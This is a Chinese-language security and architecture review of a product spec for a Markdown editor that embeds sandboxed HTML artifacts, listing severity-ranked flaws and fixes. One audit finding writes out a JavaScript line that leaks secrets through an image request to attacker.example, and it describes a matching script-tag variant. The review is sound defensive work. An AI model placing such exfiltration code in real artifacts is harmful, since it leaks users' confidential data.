# 独立红蓝对抗评审报告：`PRD-02` 双模编辑器与交互式 HTML 产物

| 属性 | 说明 |
| :--- | :--- |
| **评审对象** | [`02-dual-mode-editor-and-artifacts.md`](../../prd/02-dual-mode-editor-and-artifacts.md)（`PRD-02`） |
| **交叉核查基线** | [`00-master-prd.md`](../../prd/00-master-prd.md) · [`01-workspace-and-node-core.md`](../../prd/01-workspace-and-node-core.md) · [`03-lifecycle-management.md`](../../prd/03-lifecycle-management.md) · [`04-ai-native-and-mcp.md`](../../prd/04-ai-native-and-mcp.md) · [`05-sharing-and-external-publishing.md`](../../prd/05-sharing-and-external-publishing.md) · [`06-storage-sync-and-portability.md`](../../prd/06-storage-sync-and-portability.md) |
| **评审角色** | 独立产品与架构红蓝对抗评审（蓝方证伪） |
| **评审结论** | **`CHANGES_REQUESTED`（要求修订）** |
| **问题统计** | **高严重级别（High）：`5`** · **中严重级别（Medium）：`5`** · **低严重级别（Low）：`3`** |

---

## 1. 评审结论与六维度审计总览

### 1.1 总体判定

`PRD-02` 明确了标准 Markdown 单一事实源（Single Source of Truth, SSOT）、递归文档嵌套、`Edit | Split | Source` 三种编辑视图、空间（Space）内内容寻址去重、以及交互式 HTML 产物（HTML Artifact）一等公民定位，且开源纯净度（Shift Left `L0–L2`）核查通过，未检出私有环境信息泄露。

但在蓝方证伪与跨模块契约对账中，草案暴露出 **5 项高严重级别缺陷** 与 **5 项中严重级别缺陷**，核心集中在：
1. 共享沙箱源与 `allow-same-origin` / `connect-src 'self'` 组合引发跨产物、跨空间横向越权，且 `allow_https_media` 档位存在数据外泄绕过；
2. 跨空间移动节点时，空间隔离的媒体对象（`MediaBlob`）与 HTML 产物包（`HtmlArtifactBundle`）迁移与垃圾回收（Garbage Collection, GC）语义完全空白，且资产路径方案与 `PRD-05`/`PRD-06` 直接冲突；
3. Markdown 内嵌 HTML 产物在单节点公开分享下的隐式传递暴露，以及短期签名令牌与缓存配置破坏即时 `HTTP 410 Gone` 吊销语义；
4. 自动保存 5 分钟窗口原地折叠修订记录违背全局只追加不可变修订不变量，且核心实体字段、更新接口路径与错误码在 `PRD-00`/`01`/`02`/`04`/`05`/`06` 间多处分裂；
5. 字节级无损往返承诺与换行符规范化自相矛盾，且缺少跨块拖拽、引用式链接及 `Source → Edit` 非法语法回退的状态机定义。

依据评审门禁规则（存在任意高或中严重级别问题即驳回），本次评审给出 **`CHANGES_REQUESTED`** 结论，需在所有高、中严重级别问题收敛并完成跨模块契约对齐后复审。

### 1.2 六维度审计摘要

| 审计维度 | 判定 | 核心发现摘要 |
| :--- | :---: | :--- |
| **1. 状态机与边界闭环** | **未通过** | 缺失跨空间移动时的媒体/产物包原子迁移、Preflight 命中 `gc_state = deleting` 的并发竞态、`Source → Edit` 非法语法解析失败保护、多端热更新与中文输入法组合态（IME Composition）冲突处理。 |
| **2. 过度设计 vs 必要项缺失** | **存在偏差** | M1 阶段在 `288px` 面板引入多文件 HTML 产物包在线文本编辑属于范围膨胀且缺少全部对应 API；与此同时，单文件 HTML 更新接口、`csp_profile` 变更审计与上传分步入口选择等必要契约缺失。 |
| **3. Shift Left `L0–L2` 边界纯净度** | **通过** | 经全文核查，未发现任何私有宿主环境、个人域名、私有路径或闭源笔记格式泄露；所有示例域名均使用保留示例域（`example.com` / `.example`）。仅第 3.2 节存在一处对特定代码托管平台的零星引用，建议泛化。 |
| **4. 跨模块契约一致性** | **未通过** | `Node` 字段名与类型枚举、`NodeRevision` 不可变性与折叠策略、文档更新端点与乐观锁字段、资产引用路径格式、`csp_profile` 枚举值、HTML 包深度/文件数上限在 `PRD-00`/`01`/`02`/`03`/`04`/`05`/`06` 间存在多处硬冲突。 |
| **5. 安全与威胁模型** | **未通过** | 共享沙箱源横向越权、`allow_https_media` 经 `<img>`/`<script>` 绕过 `connect-src` 外泄数据、单节点分享隐式暴露未授权内嵌 HTML 产物、富文本粘贴外链图片本地化拉取缺少服务端请求伪造（SSRF）防护细则、离线 IndexedDB 加密与登出清理未闭环。 |
| **6. 可验证验收标准** | **部分缺失** | `AC-16` 含“无残影流畅”等主观措辞；`AC-01` 未界定 `CRLF/LF` 口径；缺少跨空间移动资产保全、跨 HTML 产物沙箱横向隔离、内嵌产物分享防越权泄露、EXIF 剥离去重一致性与离线断网恢复合并的量化验收项。 |

---

## 2. 蓝方证伪场景（Red/Blue Adversarial Counter-Examples）

以下 4 个具体反例均直接基于 `PRD-02` 现行文本与关联模块契约构造，可在不违反当前草案任何条文的前提下击穿核心安全边界或数据一致性承诺。

### 反例一：共享沙箱源跨 HTML 产物横向越权与 `allow_https_media` 数据外泄绕过

- **攻击前提**：用户按 `PRD-02` 第 6.3 节部署独立沙箱域 `https://artifacts-sandbox.example.com`（所有 Space 与所有 HTML 产物共用此源，仅按 `/s/{signed_token}/index.html` 路径区分）。用户工作区中存在严格私密空间（`Space_Private`）内的财务多文件仪表盘 `A_priv`，以及普通空间（`Space_Public`）内导入的第三方交互报告 `A_evil`。
- **击穿路径**：
  1. `PRD-02` 第 6.3 节第 2 层为多文件产物同时开启 `sandbox="allow-scripts allow-same-origin allow-downloads allow-forms"`，第 3 层默认允许 `connect-src 'self' data: blob:` 与 `worker-src 'self' blob:`。
  2. 用户在两个标签页（或同一篇文档的两张内联卡片）分别打开 `A_evil` 与 `A_priv` 时，两者处于完全相同的浏览器源（`https://artifacts-sandbox.example.com`）。`A_evil` 可通过 `BroadcastChannel`、`localStorage` / `IndexedDB` 读写污染、`StorageEvent` 监听或同源帧遍历窃取 `A_priv` 缓存状态，甚至在注册持久化服务工作线程（Service Worker）或探得 `/s/{other_token}/...` 后借助 `connect-src 'self'` 直接 `fetch()` 读取 `A_priv` 的全部机密 HTML 与 JSON 数据。
  3. 此外，若某产物开启第 6.3 节第 3 层定义的 `allow_https_media`（放行 `img-src` / `script-src` 为 `https:`），草案声称“`connect-src` 保持 `'self'` 防止静默外传数据”。但产物内脚本仅需执行 `new Image().src = "https://attacker.example/leak?d=" + encodeURIComponent(secret)` 或动态插入 `<script src="https://attacker.example/exfil?...">`，即可 100% 绕过 `connect-src` 将敏感数据外传。
- **后果**：击穿 `Space` 信任域隔离与 `SEC-02`/`SEC-03` 核心安全承诺，导致跨空间机密产物数据泄露。

### 反例二：跨空间移动文档/产物触发全量媒体 404 与原空间 GC 静默删库

- **操作前提**：用户在 `Space_A` 撰写含 5 张图片的 Markdown 文档 `M1`（正文写入 `![图](assets/9f86d081884c7d65-arch.png)`）并下挂多文件 HTML 产物子节点 `A1`。随后用户执行 `PRD-01` 第 3.5.2 节定义的合法操作：将 `M1` 及其子树从 `Space_A` 跨空间迁移至 `Space_B`。
- **击穿路径**：
  1. 按 `PRD-02` 第 5.1–5.2 节，`MediaBlob` 严格按 `(space_id, sha256)` 隔离，前端解析 `assets/<sha256_16>-<name>` 时拼接当前文档所属空间路径 `/api/v1/spaces/{space_id}/media/by-ref/{sha256_16}/...`。
  2. `PRD-02` 全文未定义跨空间移动节点时对 `MediaBlob`、`NodeAssetRef`、`HtmlArtifactBundle` 及 `NodeRevision` 历史引用的迁移逻辑。移动完成后 `M1.space_id` 变为 `Space_B`，前端立即向 `Space_B` 请求全部图片与 `A1` 产物文件，服务端全量返回 `404 Not Found`。
  3. 若仅粗暴修改 `NodeAssetRef.space_id` 而不迁移/克隆 `MediaBlob`，则 `Space_A` 的 GC 扫描器（第 5.4 节）在 7 天后判定原 `MediaBlob` 在 `Space_A` 无活跃引用，直接从底层对象存储物理删除文件，导致 `Space_B` 中已迁移文档与历史修订的媒体永久丢失；若进一步导出为 Portable Workspace Bundle，由于 `PRD-02` 第 5.1 节采用扁平 `assets/<sha256_16>-<safe_filename>.<ext>` 且声称“无需路径重写”，而深层嵌套文档 `a/b/c/doc.md` 无法以相对路径 `assets/...` 命中空间根目录 `<space_slug>/assets/<sha256_prefix_2>/<sha256>.<ext>`（`PRD-06` 第 3.2.3 节），离线打开全部断图。
- **后果**：跨空间移动与离线导出双双失效，并触发不可逆数据丢失。

### 反例三：单节点公开分享引发内嵌未授权 HTML 产物隐式泄露与 `HTTP 410` 吊销失效

- **操作前提**：`Space_S` 开启 `allow_public_share = true`。文档 `M1` 内嵌了一张同空间 HTML 产物卡片 `![[A_internal|display=card,height=480]]`，但 `A_internal` 本身未创建公开分享（含内部敏感数据）。所有者仅为 `M1` 创建一条**单节点范围（Single-Node Scope）**的 `PublicShare`（见 `PRD-05` 第 1.2 节）。
- **击穿路径**：
  1. 按 `PRD-02` 第 6.4 节，公开分享网关在渲染 `M1` 时自动为内嵌卡片 `A_internal` 签发分享作用域能力令牌并在沙箱源加载，直接突破 `PRD-05` 第 1.2 节“默认严格限定于目标单节点，严禁在未显式授权情况下暴露其他节点”的安全边界。
  2. 访客获取 `A_internal` 沙箱签名 URL（TTL `15 min`）后，所有者发现误暴露并立即撤销 `M1` 的公开分享链接（或将 `A_internal` 移入 `strict_private` 空间、软删除 `A_internal`）。
  3. `PRD-02` 第 6.4 节（L386）允许分享产物响应“设置极短校验缓存”，且第 9 节 `SEC-08` 依赖的 `share_revocation_epoch` 在 `PRD-02` 第 2.1 节与 `PRD-05` 第 2.2.2 节数据模型中均不存在；同时第 5.3 节对媒体响应设置了 `Cache-Control: private, max-age=31536000, immutable`。结果导致撤销分享后，已提取的沙箱 URL 或缓存资产仍可在窗口期内继续访问，击穿 `HTTP 410 Gone` 即时生效红线。
- **后果**：未经授权的传递性信息泄露，且撤销动作存在窗口期绕过。

### 反例四：无损往返与版本不可变性被换行符规范化、非合规源码切屏与 5 分钟修订折叠击穿

- **操作前提**：用户导入一篇由 Windows 编辑器生成的含 `CRLF` 换行、引用式链接（`[spec][ref-1]`）及原始 HTML 块的文档；随后在 `Source` 模式键入未闭合的围栏代码块（```` ```ts ````）后误触 `⌘⇧M` 切换至 `Edit` 模式；同时间另一端 AI Agent 通过 MCP 查看 `?diff=14` 或 `ShareLink` 固定至 `pinned_revision = 14`。
- **击穿路径**：
  1. 文档打开或入库时，第 8 节 `EC-01` 强制将 `CRLF` 规范化为 `LF`，直接与第 3.2 节“字节级完全一致”及 `AC-01`“原始文本 `SHA-256` 100% 一致”产生逻辑矛盾。
  2. `Source` 模式下尚未闭合的围栏块或 Frontmatter 分隔符切换进入 `Edit`（ProseMirror）解析时，解析器将后续所有段落吞入代码块；草案未定义语法异常拦截或只读/源块降级护栏，一旦触发 `1500ms` 自动保存即整篇毁损。
  3. 当用户在 5 分钟内连续编辑触发自动保存时，`PRD-02` 第 4.4 节要求“按 `5 min` 窗口归并折叠 `checkpoint_kind = autosave` 记录”，直接篡改或覆盖已落库的 `NodeRevision` 记录，违背 `PRD-00` 第 3.2 节与 `PRD-01` 第 6.3.2 节“数据库权限禁止对 `node_revisions` 执行内容 `UPDATE`”的只追加不可变红线，并使已引用的历史版本号发生内容漂移或丢失。
- **后果**：无损往返承诺失真，破坏审计追踪、Diff 审阅与固定版本分享的确定性。

---

## 3. 问题清单（按严重级别分级）

### 高严重级别（High — 必须修复）

#### `H-01` 共享沙箱源叠加 `allow-same-origin` 与 `connect-src 'self'` 导致跨产物横向越权，且 `allow_https_media` 存在外泄绕过
- **章节定位**：第 6.3 节（三层强制隔离规则，L331–L369）、第 7.3 节（L485–L495）、第 9 节 `SEC-02`/`SEC-03`（L519–L520）
- **触发条件与后果**：
  1. 多文件 HTML 产物共享同一沙箱源（`https://artifacts-sandbox.example.com`）并同时授予 `sandbox="allow-scripts allow-same-origin ..."`、`connect-src 'self'` 与 `worker-src 'self' blob:`，导致不同产物、不同 Space 间共享 `localStorage`/`IndexedDB`/`BroadcastChannel`/Service Worker 作用域并可互相 `fetch()`，彻底破坏跨空间与跨产物隔离。
  2. `allow_https_media` 档位同时放行 `img-src` / `font-src` / `style-src` / `script-src` 为 `https:`，却宣称“`connect-src` 保持 `'self'` 防止静默外传数据”——脚本可直接借由动态 `<img>` 或 `<script>` URL 查询串外泄全部页面内容。
  3. 同时违背 `PRD-00` 第 4.4 节与 `PRD-05` 第 5.2 节（强制 `connect-src 'none'` 且禁止在无子域隔离时开启 `allow-same-origin` 与 `allow-forms`）。
- **最小修复方案**：
  1. 明确双轨隔离硬约束：**模式 A（推荐，Profile B/C）**采用**每产物会话独立随机子域**（如 `https://{ephemeral_session_id}.sandbox.example.com/`，泛域名 TLS + 禁止持久化存储并下发 `Clear-Site-Data` / 禁止注册 Service Worker），仅在此唯一源前提下允许 `allow-same-origin` 与 `connect-src 'self' data: blob:`；**模式 B（单域名/Profile A 降级）**严禁设置 `allow-same-origin`，强制不透明源（Opaque Origin `null`）且 `connect-src 'none'`，`sandbox` 收敛为 `allow-scripts allow-downloads`（移除与 `form-action 'none'` 冲突的 `allow-forms`）。
  2. 删除 `allow_https_media` 中对外部 `script-src https:` 的放行（永不允许不可信产物加载外部远程脚本）；若保留纯静态媒体外链档位，必须明确标注为“存在通过图片/样式 URL 参数旁路外泄风险”，仅在 `Space.egress_policy` 显式允许且单产物二次确认后开启，且禁止在公开分享网关放宽 CSP（与 `PRD-05` 第 5.2 节对齐）。

#### `H-02` 跨空间移动节点缺少媒体与产物包原子迁移及 GC 联动，且资产路径方案与 `PRD-05`/`PRD-06` 冲突
- **章节定位**：第 2.1 节（L48–L55）、第 5.1 节（L213–L220）、第 5.2 节（L224–L228）、第 5.4 节（L239–L257）、第 8 节 `EC-09`（L509）
- **触发条件与后果**：
  1. 节点（Markdown 或 HTML 产物）跨空间移动时，由于 `MediaBlob` 按 `(space_id, sha256)` 严格隔离而前端按当前 `space_id` 拼接 `/api/v1/spaces/{space_id}/media/by-ref/{sha256_16}/{safe_filename}`，迁移后所有图片、附件、历史修订引用及 `ArtifactFileEntry` 立即 `404`，并可能在原空间 GC 周期后被物理删除。
  2. 正文引用采用 64 位截断哈希 `<sha256_16>` 作为检索键，既存在空间内碰撞未定义处理的问题，又与 `PRD-06`（`<space_slug>/assets/<sha256_prefix_2>/<sha256>.<ext>` 且按目录深度重写相对路径 `../../assets/...`）和 `PRD-05`（`/s/{key}/assets/{asset_id}/{filename}`）形成三套互不兼容的资产路径契约。
  3. 第 5.1 节断言“无需任何路径重写即可在任意本地 Markdown 阅读器离线打开”在递归嵌套子文档（`a/b/c/doc.md` 引用空间根 `assets/`）下数学上不成立；第 8 节 `EC-09` 未处理 HTML 产物包内部静态文件与挂在其下的子 Markdown 文档的命名空间碰撞（`PRD-06` 使用 `_bundle/` 隔离）。
- **最小修复方案**：
  1. 在第 5 节新增「跨空间移动资产与产物包迁移契约」：跨空间移动事务中，遍历被移动子树所有活跃版本与历史 `NodeRevision` 关联的 `MediaBlob`（含 `HtmlArtifactBundle` / `ArtifactFileEntry`），在目标空间按 `(target_space_id, sha256)` 幂等创建/复用 `MediaBlob` 元数据记录（底层不可变对象存储可按内容寻址引用计数共享或按空间键复制），同步迁移 `NodeAssetRef`、`HtmlArtifactBundle` 与 `NodeRevision` 的 `space_id`，并确保原空间 GC 引用校验覆盖跨空间共享底层存储键。
  2. 统一全系统资产标识与路径映射口径：正文存储规范与 `PRD-06` 对齐（或明确定义工作区内权威逻辑路径，在导出 Readable Mirror / Bundle 时由 `PRD-06` 按文档深度确定性重写相对路径，删除“无需路径重写”的失实声明），并将运行时 API 寻址键改为完整 `sha256` 或 `asset_id (ULID)`（消除 16 位截断歧义），与 `PRD-05` `/s/{key}/assets/{asset_id}/{filename}` 对齐。
  3. 对齐 `PRD-06` `_bundle/` 目录隔离契约，明确导出包含子文档的多文件 HTML 产物时如何保持相对路径可用（例如导出映射规则或入口路径基准声明）。

#### `H-03` 单节点公开分享隐式暴露内嵌 HTML 产物，且签名令牌与缓存策略破坏即时 `HTTP 410 Gone` 吊销
- **章节定位**：第 6.1 节（L270–L284）、第 6.3 节（L335）、第 6.4 节（L383–L388）、第 5.3 节（L233）、第 9 节 `SEC-08`（L525）
- **触发条件与后果**：
  1. Markdown 文档中内嵌 `![[ULID]]` 指向同空间另一 `html_artifact` 节点。当所有者按 `PRD-05` 创建单节点公开分享时，`PRD-02` 第 6.4 节默认自动为被嵌入产物签发分享能力令牌并渲染，绕过 `PRD-05` 单节点隔离不变量，造成未显式授权节点的传递性数据泄露。
  2. 沙箱令牌 TTL 为 `15 min` 且第 6.4 节允许“设置极短校验缓存”，而 `SEC-08` 引用的 `share_revocation_epoch` 字段在全系统数据模型（`PRD-02` 第 2.1 节与 `PRD-05` 第 2.2.2 节）中均未定义；普通图片头 `Cache-Control: private, max-age=31536000, immutable` 若复用于公开分享或受权撤销场景，同样违背 `PRD-00`/`PRD-05` 强制 `Cache-Control: no-store, private, max-age=0` 与即时 `HTTP 410 Gone` 要求。
- **最小修复方案**：
  1. 明确内嵌 HTML 产物在公开分享中的**默认封闭（Fail-Closed）策略**：单节点公开分享默认不渲染未显式授权的内嵌 `![[artifact_ULID]]`（降级为只读占位提示“内嵌交互产物未包含在本次公开分享范围内”）；仅当分享配置显式开启并经预检确认“包含当前正文直接嵌入的 N 个 HTML 产物”（或处于显式子树分享授权集合内且全部目标均属于当前空间未删除节点）时，才允许签发受限渲染令牌。
  2. 强制所有公开分享侧的产物入口、子资源及关联资产响应携带 `Cache-Control: no-store, private, max-age=0`（删除“极短校验缓存”措辞）。
  3. 明确沙箱服务端在**每次请求**时对能力令牌关联的 `(share_id, space_id, node_id, bundle_id)` 执行实时状态核验（直查数据库或同步失效内存状态，校验 `PublicShare.status == active`、`now < expires_at`、`Space.egress_policy.allow_public_share == true`、`Node.deleted_at IS NULL` 且 `Node.space_id == share.space_id`），无需虚构未定义的 `share_revocation_epoch` 字段，确保撤回、过期、删文、移空间与空间关策略在毫秒级一律返回 `HTTP 410 Gone`。

#### `H-04` 修订记录 5 分钟折叠违背只追加不可变红线，且多模块核心实体与 API 契约严重分裂
- **章节定位**：第 2.1 节（L48–L55）、第 4.4 节（L181–L186）、第 6.1–6.4 节、第 7.1–7.3 节（L391–L495）
- **触发条件与后果**：
  1. **违背只追加不可变红线**：第 4.4 节要求对 `5 min` 窗口内同操作者连续自动保存执行归并折叠，直接与 `PRD-00` 第 3.2 节和 `PRD-01` 第 6.3.2 节“数据库权限严禁对 `node_revisions` 执行内容 `UPDATE`；仅后台对超过 7 天且非检查点草稿按 30 分钟窗口压缩”正面冲突。原地改写历史 `NodeRevision` 会破坏 `pinned_revision` 分享、MCP `?diff={rev}` 与审计溯源。
  2. **多处跨模块契约分裂**（详见第 4 节核查表）：
     - `Node` 字段名与枚举：`PRD-02` 用 `node_kind` / `revision` / `markdown_body` / `content_sha256`；`PRD-00`/`01` 用 `kind` / `current_revision` / `content_body` / `content_hash`；`PRD-03` 含第三种 `note_card`；`PRD-04`/`06` 用 `node_type`。
     - 更新接口与乐观锁：`PRD-02` 为 `PUT /api/v1/nodes/{node_id}/content` + `base_revision` + 非结构化错误体 `{"error": "revision_conflict", ...}`；`PRD-01` 为 `PUT /api/v1/nodes/{id}` + `expected_revision` + 结构化错误体 `{"error": {"code": "ERR_REVISION_CONFLICT", "details": ...}}`；自动保存最大等待时长 `PRD-02` 为 `10s`，`PRD-01` 为 `15s`。
     - HTML 产物参数冲突：`csp_profile` 在 `PRD-02` 为 `strict_offline | allow_https_media`，在 `PRD-04` 为 `strict_self | sandbox_scripts`；最大文件数与路径深度在 `PRD-02`（`500` / `10`）、`PRD-04`（`100` / `10 MiB`）、`PRD-05`（深度 `16`）间各不相同。
- **最小修复方案**：
  1. 取消写路径上的 5 分钟原地折叠逻辑，严格对齐 `PRD-01` 第 6.3.2 节的只追加不可变 `NodeRevision` 写语义与后台分层压缩策略（统一 `is_checkpoint` / `checkpoint_kind` 映射及自动保存 Max-Wait 时长）。
  2. 依据 `PRD-00`/`PRD-01` 权威契约统一 `Node` 字段名、更新端点（收敛为统一端点并明确支持 `checkpoint_kind` 与 `summary`）、乐观锁字段名（统一 `expected_revision`）、结构化错误响应信封与标准错误码（如 `REVISION_CONFLICT` / `ERR_REVISION_CONFLICT` 全套统一）。
  3. 明确 `PRD-02` 对 `PRD-03` 中 `note_card`（或确认 `L0` 仅存在 `markdown` 与 `html_artifact`，同步清理 `PRD-03` 漂移）的处理，并统一 `PRD-02`/`04`/`05` 的 `csp_profile` 枚举、路径最大深度与分通道体积配额说明（明确 HTTP Multipart 上传 `50 MiB / 500 files` 与 MCP JSON 通道 `10 MiB / 100 files` 的传输层差异理由）。

#### `H-05` 三模无损往返契约内部自相矛盾，且缺失跨块编辑与非法源码切屏状态机
- **章节定位**：第 3.1 节（L88–L110）、第 3.2 节（L112–L136）、第 4.1 节（L147–L151）、第 4.5 节（L188–L202）、第 8 节 `EC-01`（L501）
- **触发条件与后果**：
  1. **内部自相矛盾**：第 3.2 节承诺“打开任意文档在三模间切换不做编辑，最终内容与原始输入字节级完全一致（`AC-01` 要求 `SHA-256` 100% 一致）”，但 `EC-01` 规定“服务端入库与编辑器内部统一按 `LF` 规范化处理”。含 `CRLF` 的历史文档在导入或打开后必然出现字节差异。
  2. **局部源码区间映射（Source Span Mapping）失控边界**：第 3.2 节宣称“仅重新序列化被修改的块级节点”，但未定义以下高频操作的降级边界：跨块选中删除/合并、使用 `⋮⋮` 手柄将块拖入/拖出引用块或列表容器（缩进前缀重构）、引用式链接定义（`[id]: url`）与脚注定义（`[^1]: ...`）的关联保留。若缺乏明确的脏区间合并与引用定义保留规则，局部区间拼接将破坏 Markdown 语法结构。
  3. **`Source → Edit` 非法语法静默损坏**：用户在 `Source` 模式键入尚未闭合的 YAML Frontmatter（单条 `---`）或未闭合围栏代码块（```` ``` ````）时切换至 `Edit` 模式，解析器将吞并全文或截断 Frontmatter；草案未规定解析异常拦截、只读降级或回退机制。
- **最小修复方案**：
  1. 澄清换行符边界契约：明确“服务端入库边界（导入/保存）统一规范化为 `LF`，工作区内已规范化的权威文档在 `Edit ↔ Split ↔ Source` 间无编辑切换必须达到 100% 字节级与 `SHA-256` 零差异；若原始文本在 `Source` 模式被粘贴含 `CRLF`，规范化仅在用户发生编辑提交时执行，不在只读浏览时置脏”。
  2. 补充 Dirty-Node 序列化与容器边界规则：明确块级脏区间以顶级块（Top-Level Block）为最小替换单元，跨块合并/跨容器拖拽时将涉及的连续顶级块合并为单一脏区间统一重序列化；引用式链接定义与脚注定义默认作为独立不可破坏段原样保留在文档原始位置（仅在源码模式编辑）。
  3. 在第 3.1 节状态机中增加 `Source → Edit` 语法完整性预检（检测未闭合 Frontmatter、未闭合围栏代码块、严重损坏表格）：命中异常时以原始透传块包裹未闭合区段（禁止吞并后续文档并保持未编辑态不置脏），同时在工具栏弹出非阻断提示引导在 `Source` 模式修正。

---

### 中严重级别（Medium — 应当修复）

#### `M-01` 媒体秒传预检存在 `deleting` 竞态丢数风险，且 `strip_exif=true` 导致秒传去重彻底失效
- **章节定位**：第 5.2 节（L224–L228）、第 5.3 节（L233）、第 5.4 节（L252–L256）、第 7.2 节（L430–L453）
- **触发条件与后果**：
  1. **Preflight 与 GC Phase 2 竞态**：第 5.2 节仅描述了 `active` 与 `unreferenced` 复活逻辑，未覆盖目标 `MediaBlob` 处于 `gc_state = deleting`（正在被后台 GC 删除底层文件）时的处理；若 Preflight 在状态切换间隙返回 `exists: true` 而未做事务级保护（或未在返回前将对象锁定/重置为 `active` 并更新 `updated_at` / 延长宽限期），客户端跳过上传后底层文件即被删除，导致永久断图。
  2. **EXIF 剥离与客户端哈希错位**：第 5.3 节要求“剥离 GPS EXIF 后计算权威 `SHA-256`”，但第 5.2 节与第 7.2 节的 Preflight 由客户端计算**原始文件**（含 EXIF）的 `SHA-256`。两者永不匹配，导致开启 `strip_exif=true` 时所有含 EXIF 照片的秒传命中率恒为 `0%`（且服务端重复入库后才触发去重）。
- **最小修复方案**：
  1. 在 Preflight 查询中严格排除 `gc_state = deleting`（遇到 `deleting` 一律返回 `exists: false` 强制走真实上传并等待/覆盖新对象键，或由唯一约束与独立版本化 `storage_key` 如 `blobs/{space_id}/{sha256}/{blob_id}` 避免旧删除任务误删新写入对象）；命中 `unreferenced` 时在同一事务内原子复活为 `active` 并刷新保护时间戳（宽限期重新计时 `24h`）。
  2. 明确 `strip_exif=true` 时的预检策略：在浏览器端先剥离 EXIF 再计算 `SHA-256`（仅用于预检提示，服务端仍强制独立剥离与权威校验），或明确声明 `strip_exif=true` 时客户端跳过 Preflight 直接流式上传由服务端剥离后按权威 `SHA-256` 幂等去重。

#### `M-02` 离线 IndexedDB 草稿“加密暂存”缺少密钥与登出清理契约，且缺失多端热更新与输入法组合态冲突保护
- **章节定位**：第 4.4 节（L186）、第 4.5 节（L198–L202）
- **触发条件与后果**：
  1. 第 4.4 节笼统写“本地 IndexedDB 加密/分空间暂存未同步草稿”，未说明浏览器端加密密钥来源（若密钥同样存在浏览器存储中则无实质加密意义），且未要求用户主动登出（Logout）或会话撤销时强制清理 IndexedDB 离线草稿，存在共享设备残留私密文档风险。
  2. `PRD-01` 第 6.2 节规定单用户多端通过 SSE（`node.revision_committed`）与 `BroadcastChannel` 实时热更新文档，但 `PRD-02` 未规定编辑器收到远端新版本事件时的状态合并规则——尤其当本地处于中文/日文输入法组合态（IME Composition）或刚键入尚未满 `1500ms` 去抖窗口时，直接覆写编辑器状态将打断输入或静默丢弃最后几秒打字内容。
- **最小修复方案**：
  1. 去除误导性的无密钥“浏览器端加密”表述，改为明确的安全边界：按 `(user_id, space_id, node_id)` 隔离存储离线草稿，并在登出、会话失效、账号切换及草稿成功同步后强制调用事务清除对应 IndexedDB 记录；对高敏 `strict_private` 空间提供“禁止离线持久化本地草稿”可选策略。
  2. 补充多端同步接入契约：收到 SSE `node.revision_committed` 且 `origin_client_id != self` 时，仅当 `is_dirty == false && !isComposing` 时静默热更新文档并保留滚动位置；若 `is_dirty == true` 或正处于 IME 组合输入态，立即标记 `has_conflict = true`、挂起自动保存并触发冲突条（与 `PRD-01` 第 6.4 节闭环）。

#### `M-03` 剪贴板富文本外链图片本地化拉取缺少 SSRF 防护细则，且 ZIP 危险文件处理存在模糊二选一
- **章节定位**：第 5.1 节（L210）、第 6.2 节（L309）、第 9 节（L516–L525）
- **触发条件与后果**：
  1. 第 5.1 节提出“从外部网页复制的富文本（可选提示是否将外链图片本地化拉取入库……严格执行 SSRF 防护）”，但第 9 节威胁模型完全遗漏该服务端外联拉取入口，未定义禁止访问的私网/回环/元数据网段（`127.0.0.0/8`、`10.0.0.0/8`、`169.254.0.0/16`、`::1`、`fc00::/7` 等）、DNS 重绑定防护、重定向跳数上限、单次拉取超时、单批次最多外链图片数及响应体流式截断上限。恶意构造的粘贴 HTML 可诱发服务端 SSRF 探测内网或打满工作线程。
  2. 第 6.2 节 L309 对 ZIP 包内 `.php`/`.sh`/`.exe` 等危险文件表述为“可拒绝或强制降级为 `application/octet-stream` 下载”，安全规则出现不确定二选一；同时未与 `PRD-05` 第 5.3 节静态白名单 MIME 规则严格对齐。
- **最小修复方案**：
  1. 在第 9 节补充 `SEC-09（富文本外链图片本地化 SSRF 与资源耗尽防护）`：显式复用 `PRD-05` 第 6.2 节的 SSRF IP 阻断网段与连接前 DNS 解析复检机制，限定仅允许 `http://` / `https://`、最多 `2` 跳重定向（每跳重检 IP）、单图超时 `10s`、单图体积沿用位图上限（`20 MiB` 流式中断）、单次粘贴批量拉取上限 `20` 张且串行/低并发限流。
  2. 收敛第 6.2 节危险文件策略：多文件 HTML 产物包明确采用**静态前端资产扩展名白名单**（与 `PRD-05` 第 5.3 节一致），禁止 `.php`/`.sh`/`.exe`/`.bat`/`.dll` 等可执行或服务端脚本文件入库（直接拒绝返回 `422` 并列出违规文件路径）。

#### `M-04` 多文件 HTML 产物包在线编辑在 M1 范围膨胀且 API 契约缺失，`EC-07` 与第 6.2 节矛盾
- **章节定位**：第 6.1 节（L268）、第 6.2 节（L292）、第 6.4 节（L376–L379）、第 7.3 节（L455–L495）、第 8 节 `EC-07`（L507）
- **触发条件与后果**：
  1. **范围膨胀与 API 空白**：第 6.4 节设计了右侧 `288px` 面板多文件树 + 主画布多文件文本在线编辑保存重建不可变 `HtmlArtifactBundle` 的轻量 Web IDE 能力，但第 7 节完全没有定义单文件 HTML 更新接口、多文件包单文件读取/修补接口、以及 `csp_profile` 切换与审计接口。将多文件在线编辑塞入 M1 基线会显著推高研发复杂度且接口无法落地。
  2. **多入口 HTML 报错行为自相矛盾**：第 6.2 节 L292 规定剥离外层目录后若存在多个顶级 `.html` 且未指定 `entry_path`，“返回 `422 Unprocessable Entity` 明确报错”；而第 8 节 `EC-07` 要求“返回候选 `.html` 列表供用户选择入口后完成导入”，却未定义两阶段上传暂存句柄（`staging_upload_id`），导致客户端被迫重传最大 `50 MiB` 的 ZIP 包。
- **最小修复方案**：
  1. 在 M1 范围收敛多文件静态包能力：**单文件 `.html` 支持在线 `Preview | Split | Source` 编辑保存**；**多文件静态包在 M1 仅提供只读文件树与源码检视、全量替换上传（生成新 `HtmlArtifactBundle`）与 `.zip` 下载**，将包内单文件增量编辑下沉至后续增强迭代（若坚持保留，则必须在第 7.3 节补齐完整的单文件读/写接口、`base_revision` 校验与大文件只读阈值）。
  2. 在第 7.3 节补齐 `PUT /api/v1/nodes/{node_id}/artifact`（支持更新单文件源码或替换多文件包，强制 `expected_revision`）与 `PATCH /api/v1/nodes/{node_id}/artifact/security`（受控修改 `csp_profile` 并记审计日志）。
  3. 统一第 6.2 节与 `EC-07`：多候选入口时返回 `422` 并携带 `candidate_entries[]` 与短时 `staging_upload_id`（TTL `10 min`），用户选定 `entry_path` 后仅需提交确认请求即可完成入库，无需重传 ZIP。

#### `M-05` GC 引用根存在双真相源与保护盲区，且验收标准存在主观措辞与关键场景漏测
- **章节定位**：第 2.1 节（L50–L55）、第 5.4 节（L239–L257）、第 10 节（L529–L609）
- **触发条件与后果**：
